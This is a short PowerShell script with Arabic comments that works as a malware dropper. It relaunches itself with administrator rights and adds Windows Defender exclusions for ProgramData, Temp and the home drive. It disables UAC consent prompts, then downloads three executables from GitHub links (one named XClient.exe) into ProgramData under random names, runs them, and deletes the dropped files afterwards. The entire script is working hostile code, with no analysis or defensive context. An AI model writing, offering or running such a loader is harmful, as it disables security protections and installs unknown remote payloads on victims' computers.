# طلب صلاحيات المسؤول تلقائياً إذا لم تكن متوفرة
if (-NOT ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    $arguments = "-ExecutionPolicy Bypass -File `"$PSCommandPath`""
    Start-Process powershell.exe -ArgumentList $arguments -Verb RunAs
    exit
}

$Itemssssx = @()

# إضافة استثناءات لبرنامج الحماية
Add-MpPreference -ExclusionPath $Env:ProgramData, $Env:Temp, $Env:HomeDrive -ErrorAction SilentlyContinue

# تعطيل تنبيهات الـ UAC (اختياري)
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name "ConsentPromptBehaviorAdmin" -Value 0 -Type DWord -ErrorAction SilentlyContinue

# تحميل وتشغيل الملف الأول
$DeRooter = "https://github.com/FaresEI3RAB/Files/raw/refs/heads/main/Uninstaller.d"
$j3owB = Join-Path $Env:ProgramData 'j3owB.exe'
try {
    Invoke-WebRequest -Uri $DeRooter -OutFile $j3owB -UseBasicParsing
    Start-Process $j3owB
    $Itemssssx += $j3owB
} catch {}

# تحميل وتشغيل الملف الثاني
$Payload0 = "https://github.com/vibezimmer662-bot/..ld/blob/main/XClient.exe"
$rB5SO0 = Join-Path $Env:ProgramData 'SVrB5SO0.exe'
try {
    Invoke-WebRequest -Uri $Payload0 -OutFile $rB5SO0 -UseBasicParsing
    Start-Process $rB5SO0
} catch {}

# تحميل وتشغيل الملف الثالث
$Rooter = "https://github.com/FaresEI3RAB/Files/raw/refs/heads/main/sv.x1"
$cZp98 = Join-Path $Env:ProgramData 'cZp98.exe'
try {
    Invoke-WebRequest -Uri $Rooter -OutFile $cZp98 -UseBasicParsing
    Start-Process $cZp98 -Verb RunAs
    $Itemssssx += $cZp98
} catch {}

# الانتظار قليلاً ثم محاولة تنظيف الملفات
Start-Sleep -Seconds 5
foreach ($Item in $Itemssssx) {
    if (Test-Path $Item) {
        Remove-Item $Item -Force -ErrorAction SilentlyContinue
    }
}